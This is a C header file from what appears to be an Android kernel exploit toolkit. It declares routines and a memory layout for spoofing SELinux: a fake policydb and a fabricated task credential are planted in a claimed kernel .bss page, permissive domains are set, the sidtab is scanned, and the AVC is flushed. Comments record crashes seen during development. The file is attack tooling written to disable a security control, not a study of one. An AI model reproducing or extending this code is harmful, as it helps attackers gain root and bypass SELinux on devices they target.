/*
 * selinux_spoof — scratch selection + fake policydb + permissive + sidtab scan
 * + avc flush.
 * Layer: selinux.
 * Target-agnostic logic; all device-specific offsets live in target.h.
 */
#ifndef SELINUX_SPOOF_H
#define SELINUX_SPOOF_H

#include <stdint.h>

/* -------------------------------------------------------------------------
 * Persistent kernel scratch page.
 *
 * The fake policydb and the fabricated SELinux cred blob must NOT live in
 * pages that are only pinned by a user process: every USB reconfiguration
 * makes init kill adbd's whole process cgroup (pstore 267s: slub BUG in
 * put_cred_rcu; pstore 73s: symtab_search UAF after the keeper died).  Both
 * kernel pointers (selinux_state.policy, cred->security) then referenced
 * freed/reused pages.
 *
 * Claim one all-zero page inside the kernel image .bss instead.  It belongs
 * to the kernel image, is never reclaimed, and survives the keeper/worker.
 *
 * Layout of the claimed 4KB page:
 *   0x000  struct selinux_policy fake head (first 8 bytes zero)
 *   0x008  policydb header copy (0x800)
 *   0x808  up to 12 permissive ebitmap nodes (12 * 0x40)
 *   0xB40  fabricated task_security_struct (0x40)
 *   0xF00  ownership magic
 * ------------------------------------------------------------------------- */
#define SCR_POLICY_OFF 0x000
#define SCR_PDB_OFF    0x008
#define SCR_NODES_OFF  0x808
#define SCR_TSEC_OFF   0xB40
#define SCR_MAGIC_OFF  0xF00
#define SCR_MAGIC      0x5343525F44425031ULL

struct resolved_sids {
  uint32_t shell;
  uint32_t shell_exec;
  uint32_t toolbox_exec;
  uint32_t block_dev;
  uint32_t sys_data_root;
  uint32_t sys_data;
  uint32_t shell_data;
  uint32_t tmpfs;
  uint32_t sys_file;
  uint32_t vendor_file;
  uint32_t init_type;   /* policydb type ID of sid 73 (u:r:init:s0) */
};

uintptr_t hvc3_scratch(int fd);
void hvc3_fake_policydb(int fd, uintptr_t page_base, uint64_t policy,
                        uint32_t init_type);
int scan_sidtab(int fd, struct resolved_sids *res);

#endif /* SELINUX_SPOOF_H */